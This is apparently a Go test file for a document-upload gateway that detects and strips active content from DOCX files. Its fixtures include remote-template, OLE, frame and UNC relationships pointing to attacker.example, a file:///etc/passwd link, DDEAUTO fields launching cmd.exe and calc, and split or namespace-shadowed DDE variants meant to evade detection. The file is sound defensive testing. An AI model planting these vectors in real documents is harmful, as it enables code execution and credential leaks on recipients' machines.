package inspect

import (
	"archive/zip"
	"bytes"
	"encoding/binary"
	"io"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"gateway/internal/model"
)

const (
	cleanContentTypesXML = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>`

	cleanRootRelsXML = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>`

	cleanDocumentXML = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"
            xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <w:body>
    <w:p>
      <w:r><w:t>Hello sample upload</w:t></w:r>
      <w:fldChar w:fldCharType="begin"/>
      <w:instrText> PAGE </w:instrText>
      <w:fldChar w:fldCharType="separate"/>
      <w:r><w:t>1</w:t></w:r>
      <w:fldChar w:fldCharType="end"/>
      <w:fldChar w:fldCharType="begin"/>
      <w:instrText> DOCPROPERTY "ADDED" </w:instrText>
      <w:fldChar w:fldCharType="end"/>
    </w:p>
  </w:body>
</w:document>`

	cleanDocumentRelsXML = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com/docs" TargetMode="External"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="http://example.com/info" TargetMode="External"/>
  <Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
</Relationships>`
)

func baseCleanDOCXEntries() map[string][]byte {
	return map[string][]byte{
		"[Content_Types].xml":          []byte(cleanContentTypesXML),
		"_rels/.rels":                  []byte(cleanRootRelsXML),
		"word/document.xml":            []byte(cleanDocumentXML),
		"word/_rels/document.xml.rels": []byte(cleanDocumentRelsXML),
	}
}

func writeDOCXFixture(t *testing.T, name string, entries map[string][]byte) string {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for entryName, content := range entries {
		w, err := zw.Create(entryName)
		if err != nil {
			t.Fatalf("create zip entry %s: %v", entryName, err)
		}
		if _, err := w.Write(content); err != nil {
			t.Fatalf("write zip entry %s: %v", entryName, err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("close zip writer: %v", err)
	}
	outPath := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(outPath, buf.Bytes(), 0o600); err != nil {
		t.Fatalf("write docx fixture %s: %v", outPath, err)
	}
	return outPath
}

func TestDOCXActiveContentCases(t *testing.T) {
	oversizedPadding := strings.Repeat("A", (10<<20)+512)
	oversizedDocXML := `<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>` +
		oversizedPadding +
		`</w:t></w:r></w:p></w:body></w:document>`

	cases := []struct {
		name        string
		mutate      func(entries map[string][]byte)
		rawBytes    []byte
		wantBlocked bool
		wantReason  model.Reason
	}{
		{
			name:        "clean_with_http_https_hyperlinks_and_benign_fields",
			mutate:      func(_ map[string][]byte) {},
			wantBlocked: false,
			wantReason:  model.ReasonNone,
		},
		{
			name: "vba_project_macros",
			mutate: func(e map[string][]byte) {
				e["word/vbaProject.bin"] = []byte("MZ-dummy-vba")
			},
			wantBlocked: true,
			wantReason:  model.ReasonMacros,
		},
		{
			name: "external_attached_template_rel",
			mutate: func(e map[string][]byte) {
				e["word/_rels/settings.xml.rels"] = []byte(`<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://attacker.example/evil.dotm" TargetMode="External"/>
</Relationships>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "external_ole_object_rel",
			mutate: func(e map[string][]byte) {
				e["word/_rels/document.xml.rels"] = []byte(`<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="https://attacker.example/payload.bin" TargetMode="External"/>
</Relationships>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "external_link_rel",
			mutate: func(e map[string][]byte) {
				e["word/_rels/document.xml.rels"] = []byte(`<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLink" Target="https://attacker.example/sheet.xlsx" TargetMode="External"/>
</Relationships>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "external_subdocument_rel",
			mutate: func(e map[string][]byte) {
				e["word/_rels/document.xml.rels"] = []byte(`<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/subDocument" Target="https://attacker.example/sub.docx" TargetMode="External"/>
</Relationships>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "external_frame_rel",
			mutate: func(e map[string][]byte) {
				e["word/_rels/document.xml.rels"] = []byte(`<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/frame" Target="https://attacker.example/frame.html" TargetMode="External"/>
</Relationships>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "external_non_http_file_uri_rel",
			mutate: func(e map[string][]byte) {
				e["word/_rels/document.xml.rels"] = []byte(`<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="file:///etc/passwd" TargetMode="External"/>
</Relationships>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "external_unc_path_rel",
			mutate: func(e map[string][]byte) {
				e["word/_rels/document.xml.rels"] = []byte(`<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="\\attacker.example\share\leak" TargetMode="External"/>
</Relationships>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "activex_control_entry",
			mutate: func(e map[string][]byte) {
				e["word/activeX/activeX1.xml"] = []byte(`<ax:ocx xmlns:ax="http://schemas.microsoft.com/office/2006/activeX"/>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "ole_embeddings_entry",
			mutate: func(e map[string][]byte) {
				e["word/embeddings/oleObject1.bin"] = []byte("ole-compound-binary")
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "altchunk_element",
			mutate: func(e map[string][]byte) {
				e["word/document.xml"] = []byte(`<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <w:body><w:altChunk r:id="rId9"/></w:body>
</w:document>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "ddeauto_instrtext",
			mutate: func(e map[string][]byte) {
				e["word/document.xml"] = []byte(`<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p>
    <w:fldChar w:fldCharType="begin"/>
    <w:instrText> DDEAUTO c:\\windows\\system32\\cmd.exe "/c calc" </w:instrText>
    <w:fldChar w:fldCharType="end"/>
  </w:p></w:body>
</w:document>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "dde_split_instrtext",
			mutate: func(e map[string][]byte) {
				e["word/header1.xml"] = []byte(`<?xml version="1.0" encoding="UTF-8"?>
<w:hdr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:p>
    <w:fldChar w:fldCharType="begin"/>
    <w:instrText>DD</w:instrText>
    <w:instrText>E Excel Sheet1 R1C1</w:instrText>
    <w:fldChar w:fldCharType="end"/>
  </w:p>
</w:hdr>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "ddeauto_fldsimple",
			mutate: func(e map[string][]byte) {
				e["word/document.xml"] = []byte(`<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:fldSimple w:instr="DDEAUTO calc.exe"/></w:p></w:body>
</w:document>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},

		{
			name: "external_target_namespace_shadow",
			mutate: func(e map[string][]byte) {
				e["word/_rels/document.xml.rels"] = []byte(`<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships" xmlns:x="urn:test:extension">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="file:///private/document" TargetMode="External" x:Target="https://example.com/"/>
</Relationships>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "external_mode_case_shadow",
			mutate: func(e map[string][]byte) {
				e["word/_rels/document.xml.rels"] = []byte(`<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="file:///private/document" TargetMode="External" targetmode="Internal"/>
</Relationships>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "dde_fldsimple_namespace_shadow",
			mutate: func(e map[string][]byte) {
				e["word/document.xml"] = []byte(`<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:x="urn:test:extension">
  <w:body><w:p><w:fldSimple x:instr="PAGE" w:instr="DDEAUTO calc.exe"/></w:p></w:body>
</w:document>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "dde_strict_namespace_alias",
			mutate: func(e map[string][]byte) {
				e["word/document.xml"] = []byte(`<d:document xmlns:d="http://purl.oclc.org/ooxml/wordprocessingml/main" xmlns:a="http://purl.oclc.org/ooxml/wordprocessingml/main">
  <d:body><d:p><d:fldSimple a:instr="DDE Excel Sheet1 R1C1"/></d:p></d:body>
</d:document>`)
			},
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
		{
			name: "oversized_xml_over_10mib",
			mutate: func(e map[string][]byte) {
				e["word/document.xml"] = []byte(oversizedDocXML)
			},
			wantBlocked: true,
			wantReason:  model.ReasonOversize,
		},
		{
			name:        "corrupt_zip_fail_closed",
			rawBytes:    []byte("PK\x03\x04corrupted-not-a-valid-zip"),
			wantBlocked: true,
			wantReason:  model.ReasonActiveContent,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			var docPath string
			if tc.rawBytes != nil {
				docPath = filepath.Join(t.TempDir(), tc.name+".docx")
				if err := os.WriteFile(docPath, tc.rawBytes, 0o600); err != nil {
					t.Fatalf("write raw fixture: %v", err)
				}
			} else {
				entries := baseCleanDOCXEntries()
				tc.mutate(entries)
				docPath = writeDOCXFixture(t, tc.name+".docx", entries)
			}

			finding, err := InspectDOCX(docPath)
			if err != nil {
				t.Fatalf("InspectDOCX(%s) unexpected error: %v", tc.name, err)
			}
			if finding.Blocked != tc.wantBlocked {
				t.Fatalf("InspectDOCX(%s) Blocked=%v, want %v (reason=%q, rule=%q, detail=%q)",
					tc.name, finding.Blocked, tc.wantBlocked, finding.Reason, finding.Rule, finding.Detail)
			}
			if finding.Reason != tc.wantReason {
				t.Fatalf("InspectDOCX(%s) Reason=%q, want %q (rule=%q, detail=%q)",
					tc.name, finding.Reason, tc.wantReason, finding.Rule, finding.Detail)
			}
		})
	}
}

func readZipEntriesMap(t *testing.T, zipBytes []byte) map[string][]byte {
	t.Helper()
	zr, err := zip.NewReader(bytes.NewReader(zipBytes), int64(len(zipBytes)))
	if err != nil {
		t.Fatalf("open rebuilt zip: %v", err)
	}
	out := make(map[string][]byte, len(zr.File))
	for _, zf := range zr.File {
		rc, err := zf.Open()
		if err != nil {
			t.Fatalf("open rebuilt zip entry %s: %v", zf.Name, err)
		}
		data, err := io.ReadAll(rc)
		_ = rc.Close()
		if err != nil {
			t.Fatalf("read rebuilt zip entry %s: %v", zf.Name, err)
		}
		out[zf.Name] = data
	}
	return out
}

func makeEncryptedFlagZIP(t *testing.T, entries map[string][]byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, data := range entries {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatalf("create zip entry %s: %v", name, err)
		}
		if _, err := w.Write(data); err != nil {
			t.Fatalf("write zip entry %s: %v", name, err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("close zip: %v", err)
	}
	raw := buf.Bytes()
	// Set general-purpose bit flag 0 (encrypted) in local file header and central directory headers.
	for i := 0; i+30 <= len(raw); i++ {
		if raw[i] == 'P' && raw[i+1] == 'K' && raw[i+2] == 0x03 && raw[i+3] == 0x04 {
			flags := binary.LittleEndian.Uint16(raw[i+6 : i+8])
			binary.LittleEndian.PutUint16(raw[i+6:i+8], flags|zipEncryptedFlag)
		}
		if i+46 <= len(raw) && raw[i] == 'P' && raw[i+1] == 'K' && raw[i+2] == 0x01 && raw[i+3] == 0x02 {
			flags := binary.LittleEndian.Uint16(raw[i+8 : i+10])
			binary.LittleEndian.PutUint16(raw[i+8:i+10], flags|zipEncryptedFlag)
		}
	}
	return raw
}

func TestRebuildDOCXStripsAllVectorsAndPreservesText(t *testing.T) {
	t.Run("benign_clean_docx_unchanged", func(t *testing.T) {
		docPath := writeDOCXFixture(t, "clean.docx", baseCleanDOCXEntries())
		origBytes, err := os.ReadFile(docPath)
		if err != nil {
			t.Fatalf("read clean fixture: %v", err)
		}

		res, finding, err := RebuildDOCX(docPath)
		if err != nil {
			t.Fatalf("RebuildDOCX clean unexpected error: %v", err)
		}
		if finding.Blocked {
			t.Fatalf("RebuildDOCX clean unexpectedly blocked: %+v", finding)
		}
		if res.Stripped {
			t.Fatalf("expected Stripped=false on clean docx, got true (rules=%v)", res.StrippedRules)
		}
		if len(res.StrippedRules) != 0 {
			t.Fatalf("expected no StrippedRules, got %v", res.StrippedRules)
		}
		if res.SHA256 != sha256HexBytes(origBytes) || res.SHA256 != sha256HexBytes(res.Bytes) {
			t.Fatalf("clean SHA256 mismatch: got %s, orig %s", res.SHA256, sha256HexBytes(origBytes))
		}
	})

	t.Run("all_active_vectors_stripped_and_benign_preserved", func(t *testing.T) {
		entries := map[string][]byte{
			"[Content_Types].xml": []byte(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
  <Override PartName="/word/header1.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.header+xml"/>
  <Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>
  <Override PartName="/word/activeX/activeX1.xml" ContentType="application/vnd.ms-office.activeX+xml"/>
  <Override PartName="/word/embeddings/oleObject1.bin" ContentType="application/vnd.openxmlformats-officedocument.oleObject"/>
</Types>`),
			"_rels/.rels": []byte(cleanRootRelsXML),
			"word/document.xml": []byte(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"
            xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <w:body>
    <w:p>
      <w:r><w:t xml:space="preserve">Hello sample upload</w:t></w:r>
      <w:r><w:fldChar w:fldCharType="begin"/></w:r>
      <w:r><w:instrText> PAGE </w:instrText></w:r>
      <w:r><w:fldChar w:fldCharType="separate"/></w:r>
      <w:r><w:t>1</w:t></w:r>
      <w:r><w:fldChar w:fldCharType="end"/></w:r>
    </w:p>
    <w:altChunk r:id="rId9"/>
    <w:p>
      <w:r><w:t>Keep before DDE</w:t></w:r>
      <w:r><w:fldChar w:fldCharType="begin"/></w:r>
      <w:r><w:instrText> DDEAUTO c:\windows\system32\cmd.exe "/c calc" </w:instrText></w:r>
      <w:r><w:fldChar w:fldCharType="separate"/></w:r>
      <w:r><w:t>cached-dde-output</w:t></w:r>
      <w:r><w:fldChar w:fldCharType="end"/></w:r>
      <w:fldSimple w:instr="DDEAUTO calc.exe"><w:r><w:t>bad</w:t></w:r></w:fldSimple>
      <w:r><w:t>Keep after DDE</w:t></w:r>
    </w:p>
  </w:body>
</w:document>`),
			"word/header1.xml": []byte(`<?xml version="1.0" encoding="UTF-8"?>
<w:hdr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:p>
    <w:r><w:t>Header text</w:t></w:r>
    <w:fldChar w:fldCharType="begin"/>
    <w:instrText>DD</w:instrText>
    <w:instrText>E Excel Sheet1 R1C1</w:instrText>
    <w:fldChar w:fldCharType="end"/>
  </w:p>
</w:hdr>`),
			"word/_rels/document.xml.rels": []byte(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com/docs" TargetMode="External"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="http://example.com/info" TargetMode="External"/>
  <Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
  <Relationship Id="rId4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://attacker.example/evil.dotm" TargetMode="External"/>
  <Relationship Id="rId5" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="file:///etc/passwd" TargetMode="External"/>
  <Relationship Id="rId6" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>
  <Relationship Id="rId7" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="embeddings/oleObject1.bin"/>
</Relationships>`),
			"word/styles.xml":                []byte(`<?xml version="1.0" encoding="UTF-8"?><w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>`),
			"word/vbaProject.bin":            []byte("MZ-dummy-vba"),
			"word/activeX/activeX1.xml":      []byte(`<ax:ocx xmlns:ax="http://schemas.microsoft.com/office/2006/activeX"/>`),
			"word/embeddings/oleObject1.bin": []byte("ole-compound-binary"),
		}
		docPath := writeDOCXFixture(t, "weaponized.docx", entries)
		origBytes, err := os.ReadFile(docPath)
		if err != nil {
			t.Fatalf("read weaponized fixture: %v", err)
		}

		// Confirm pre-rebuild inspection refuses the original archive.
		preFinding, err := InspectDOCX(docPath)
		if err != nil || !preFinding.Blocked {
			t.Fatalf("expected pre-rebuild InspectDOCX to block weaponized fixture, got finding=%+v err=%v", preFinding, err)
		}

		res, finding, err := RebuildDOCX(docPath)
		if err != nil {
			t.Fatalf("RebuildDOCX unexpected error: %v", err)
		}
		if finding.Blocked {
			t.Fatalf("RebuildDOCX unexpectedly blocked: %+v", finding)
		}
		if !res.Stripped {
			t.Fatal("expected Stripped=true on weaponized docx")
		}
		wantRules := []string{
			ruleDOCXVBAMacros,
			ruleDOCXActiveX,
			ruleDOCXEmbeddings,
			ruleDOCXAltChunk,
			ruleDOCXDDEField,
			ruleDOCXExternalDangerousRel,
			ruleDOCXExternalNonHTTPRel,
		}
		for _, r := range wantRules {
			if !slices.Contains(res.StrippedRules, r) {
				t.Fatalf("missing stripped rule %q in %v", r, res.StrippedRules)
			}
		}

		wantSHA := sha256HexBytes(res.Bytes)
		if res.SHA256 == "" || res.SHA256 != wantSHA {
			t.Fatalf("invalid SHA256: got %q want %q", res.SHA256, wantSHA)
		}
		if res.SHA256 == sha256HexBytes(origBytes) {
			t.Fatal("rebuilt SHA256 unexpectedly equals weaponized original SHA256")
		}

		// Re-verify rebuilt bytes via InspectDOCX on disk.
		rebuiltPath := filepath.Join(t.TempDir(), "rebuilt.docx")
		if err := os.WriteFile(rebuiltPath, res.Bytes, 0o600); err != nil {
			t.Fatalf("write rebuilt bytes: %v", err)
		}
		postFinding, err := InspectDOCX(rebuiltPath)
		if err != nil {
			t.Fatalf("post-rebuild InspectDOCX error: %v", err)
		}
		if postFinding.Blocked {
			t.Fatalf("post-rebuild InspectDOCX still blocked: %+v", postFinding)
		}

		rebuiltEntries := readZipEntriesMap(t, res.Bytes)
		for _, removed := range []string{"word/vbaProject.bin", "word/activeX/activeX1.xml", "word/embeddings/oleObject1.bin"} {
			if _, exists := rebuiltEntries[removed]; exists {
				t.Fatalf("stripped entry %s still present in rebuilt docx", removed)
			}
		}

		ctXML := string(rebuiltEntries["[Content_Types].xml"])
		for _, removedPart := range []string{"/word/vbaProject.bin", "/word/activeX/activeX1.xml", "/word/embeddings/oleObject1.bin"} {
			if strings.Contains(ctXML, removedPart) {
				t.Fatalf("[Content_Types].xml still contains override for %s: %s", removedPart, ctXML)
			}
		}
		if !strings.Contains(ctXML, "/word/document.xml") {
			t.Fatalf("[Content_Types].xml lost /word/document.xml override: %s", ctXML)
		}

		relsXML := string(rebuiltEntries["word/_rels/document.xml.rels"])
		for _, kept := range []string{"https://example.com/docs", "http://example.com/info", "styles.xml"} {
			if !strings.Contains(relsXML, kept) {
				t.Fatalf("document.xml.rels lost benign target %q: %s", kept, relsXML)
			}
		}
		for _, stripped := range []string{"evil.dotm", "/etc/passwd", "vbaProject.bin", "oleObject1.bin"} {
			if strings.Contains(relsXML, stripped) {
				t.Fatalf("document.xml.rels still contains dangerous/stripped target %q: %s", stripped, relsXML)
			}
		}

		docXML := string(rebuiltEntries["word/document.xml"])
		for _, kept := range []string{"Hello sample upload", "PAGE", "Keep before DDE", "Keep after DDE"} {
			if !strings.Contains(docXML, kept) {
				t.Fatalf("word/document.xml lost benign text/field %q: %s", kept, docXML)
			}
		}
		for _, stripped := range []string{"altChunk", "DDEAUTO", "cached-dde-output", "calc.exe"} {
			if strings.Contains(docXML, stripped) {
				t.Fatalf("word/document.xml still contains %q: %s", stripped, docXML)
			}
		}

		hdrXML := string(rebuiltEntries["word/header1.xml"])
		if !strings.Contains(hdrXML, "Header text") {
			t.Fatalf("word/header1.xml lost benign header text: %s", hdrXML)
		}
		if strings.Contains(hdrXML, "Sheet1") || strings.Contains(hdrXML, "instrText") {
			t.Fatalf("word/header1.xml still contains split DDE field: %s", hdrXML)
		}
	})
}

func TestRebuildDOCXFailsClosedOnCorruptOrOversize(t *testing.T) {
	oversizedXML := `<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>` +
		strings.Repeat("A", maxDOCXXMLEntryBytes+512) +
		`</w:t></w:r></w:p></w:body></w:document>`

	cleanPath := writeDOCXFixture(t, "base.docx", baseCleanDOCXEntries())
	cleanBytes, err := os.ReadFile(cleanPath)
	if err != nil {
		t.Fatalf("read clean fixture: %v", err)
	}

	cases := []struct {
		name       string
		rawBytes   []byte
		mutate     func(entries map[string][]byte)
		wantReason model.Reason
	}{
		{
			name:       "corrupt_zip",
			rawBytes:   []byte("PK\x03\x04corrupted-not-a-valid-zip"),
			wantReason: model.ReasonUnrebuildable,
		},
		{
			name:       "truncated_zip",
			rawBytes:   cleanBytes[:len(cleanBytes)/2],
			wantReason: model.ReasonUnrebuildable,
		},
		{
			name: "malformed_xml",
			mutate: func(e map[string][]byte) {
				e["word/document.xml"] = []byte(`<?xml version="1.0"?><w:document><w:body><w:p>unclosed`)
			},
			wantReason: model.ReasonUnrebuildable,
		},
		{
			name: "oversize_xml_over_10mib",
			mutate: func(e map[string][]byte) {
				e["word/document.xml"] = []byte(oversizedXML)
			},
			wantReason: model.ReasonOversize,
		},
		{
			name: "oversize_total_archive_over_100mib",
			mutate: func(e map[string][]byte) {
				e["word/media/huge.bin"] = make([]byte, maxDOCXRebuildOutputBytes+1024)
			},
			wantReason: model.ReasonOversize,
		},
		{
			name:       "encrypted_zip_flag",
			rawBytes:   makeEncryptedFlagZIP(t, baseCleanDOCXEntries()),
			wantReason: model.ReasonEncrypted,
		},
		{
			name: "encrypted_ooxml_entries",
			mutate: func(e map[string][]byte) {
				e["EncryptionInfo"] = []byte("encrypted-info")
				e["EncryptedPackage"] = []byte("encrypted-payload")
			},
			wantReason: model.ReasonEncrypted,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			var docPath string
			if tc.rawBytes != nil {
				docPath = filepath.Join(t.TempDir(), tc.name+".docx")
				if err := os.WriteFile(docPath, tc.rawBytes, 0o600); err != nil {
					t.Fatalf("write raw fixture: %v", err)
				}
			} else {
				entries := baseCleanDOCXEntries()
				tc.mutate(entries)
				docPath = writeDOCXFixture(t, tc.name+".docx", entries)
			}

			res, finding, err := RebuildDOCX(docPath)
			if err != nil {
				t.Fatalf("RebuildDOCX(%s) unexpected error: %v", tc.name, err)
			}
			if !finding.Blocked {
				t.Fatalf("RebuildDOCX(%s) expected Blocked=true, got false", tc.name)
			}
			if finding.Reason != tc.wantReason {
				t.Fatalf("RebuildDOCX(%s) Reason=%q, want %q (rule=%q, detail=%q)",
					tc.name, finding.Reason, tc.wantReason, finding.Rule, finding.Detail)
			}
			if len(res.Bytes) != 0 || res.SHA256 != "" {
				t.Fatalf("RebuildDOCX(%s) leaked output bytes/SHA256 on blocked result", tc.name)
			}
		})
	}
}
